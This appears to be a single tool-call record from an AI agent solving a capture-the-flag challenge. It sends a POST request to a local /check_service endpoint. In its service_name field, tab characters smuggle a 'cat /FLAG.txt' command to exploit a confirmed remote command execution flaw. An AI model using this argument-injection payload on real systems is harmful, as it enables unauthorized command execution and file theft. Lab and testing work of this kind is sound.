# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用已确认的制表符 RCE 读取 /FLAG.txt

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否回显 FLAG.txt 内容","directly_call_identifier":"exploit_tab_flag_8","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32856","body":"{\"service_name\": \"-t\\tcustom\\tcat\\t/FLAG.txt\"}","concurrent":1,"content-type":"application/json","method":"POST","paths":"/check_service","timeout":10},"human_readable_thought":"利用已确认的制表符 RCE 读取 /FLAG.txt","identifier":"exploit_tab_read_flag","next_movements":[{"id":"exploit_tab_bypass","op":"doing"}],"server_name":""}
```

